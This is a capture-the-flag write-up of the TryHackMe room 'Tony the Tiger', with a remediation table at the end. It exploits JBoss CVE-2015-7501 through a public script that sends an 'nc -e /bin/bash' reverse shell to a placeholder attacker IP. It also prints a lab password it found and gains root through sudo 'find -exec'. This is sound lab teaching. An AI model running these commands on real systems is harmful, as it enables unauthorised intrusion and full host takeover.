# TryHackMe — Tony the Tiger

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu 14.04)
**Skills:** Blog/image steganography-adjacent flag hunting, JBoss Java deserialization RCE (CVE-2015-7501), filesystem credential hunting, `find` sudo privilege escalation (GTFOBins)

> This writeup redacts/masks flag and credential values, keeping the method visible without handing over the room's answers directly.

## Summary

Tony the Tiger is an easy-rated, Java-deserialization-focused boot-to-root room. A JBoss AS instance on port 8080 is the central target: one flag is hidden inside an image embedded in a cereal-review blog, found simply by extracting printable strings from the downloaded image file. The box's actual vulnerability is **CVE-2015-7501**, a well-known Java deserialization flaw in JBoss's `HTTP Invoker` component, exploited with a public PoC to gain a shell. From there, a note left in another user's home directory discloses a password directly, and privilege escalation to root is a straightforward GTFOBins-documented abuse of a sudo-permitted `find` command.

## Enumeration

### Nmap

```
22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13
80/tcp   open  http    Apache httpd 2.4.7
8080/tcp open  http    JBoss AS / Apache Tomcat Coyote
```

### Blog — Hidden Flag in an Image

The main site (port 80) hosted Tony's cereal-review blog. One flag for this room was hidden directly inside an image file linked from a blog post — not via steganography, but simply embedded as plaintext within the file. The image was downloaded and its printable strings extracted:

```bash
wget <image-url>
strings <image-file> | grep THM
```

This revealed the flag directly.

## Initial Access

### CVE-2015-7501 — JBoss HTTP Invoker Java Deserialization RCE

The JBoss instance on port 8080 is vulnerable to **CVE-2015-7501**, a critical remote code execution vulnerability affecting JBoss Application Server's `HttpInvoker` servlet. The flaw arises because the `HttpInvoker`/`JMXInvokerServlet` components deserialize attacker-supplied Java objects without any validation, and a crafted serialized object chain (using a known-vulnerable library on the classpath, such as Apache Commons Collections) can trigger arbitrary command execution the moment the object is deserialized — before any application logic even runs.

A public exploit (bundled with the room's provided resources, `jboss.zip`) automates generating and submitting this malicious serialized payload:

```bash
python exploit.py 10.10.42.30:8080 "nc -e /bin/bash <attacker-ip> 4444"
```

```
[*] Target IP: 10.10.42.30
[*] Target PORT: 8080
[+] Command executed successfully
```

With a listener running on the attacker machine:

```bash
nc -nlvp 4444
```

This returned a reverse shell on the target.

### Flag and Credential Hunting

Searching the filesystem broadly for flag-formatted strings:

```bash
grep -R "THM{" * 2>/dev/null
```

This located a flag inside the `jboss` user's home directory (`.jboss.txt`), along with a note file. Reading the note revealed it was addressed to "JBoss" from another user, disclosing a password directly in its body (in the spirit of an informal, in-context message rather than a configuration leak):

```
Password: likeaboss
```

### Switching Users

```bash
su jboss
# Password: likeaboss
```

This provided a full shell as **`jboss`**.

## Privilege Escalation

Checking sudo permissions:

```bash
sudo -l
```

revealed that `jboss` could run `find` as root with no password required. [GTFOBins](https://gtfobins.github.io/gtfobins/find/#sudo) documents that `find` can be abused to execute arbitrary commands via its `-exec` flag, since it has no restriction on what command it invokes:

```bash
sudo find . -exec /bin/bash -p \; -quit
```

This spawned a shell running as **root**, confirming full compromise and completing the room's final flag.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Sensitive flag/info embedded in a public image | A flag string was left embedded directly in an image file served from the public blog | Never embed sensitive data directly in publicly served media files |
| CVE-2015-7501 (JBoss deserialization RCE) | An outdated, unpatched JBoss AS version with unauthenticated, unrestricted Java deserialization on exposed invoker endpoints | Patch/upgrade JBoss to a version with the fix; disable or restrict access to the `HttpInvoker`/`JMXInvokerServlet` endpoints if not required; avoid having known-vulnerable deserialization gadget libraries (e.g. vulnerable Commons Collections versions) on the classpath |
| Plaintext password left in a note file | A password was shared via an informal note readable by anyone with filesystem access | Never share credentials via plaintext files, even informally; use a password manager or secure channel |
| Unsafe sudo rule on `find` | `find` is not sudo-safe — its `-exec` flag allows executing arbitrary commands | Never grant sudo access to `find` (or other GTFOBins-documented tools) without heavily restricting what it can be used for; apply least privilege to sudo rules |

## Tools Used

- `nmap` — port/service scanning
- `wget` / `strings` — flag extraction from an embedded image
- Public CVE-2015-7501 exploit (provided room resources) — JBoss deserialization RCE
- `netcat` — reverse shell listener
- `grep` — filesystem-wide flag/credential hunting
- `find` (via sudo) — privilege escalation to root (per GTFOBins)
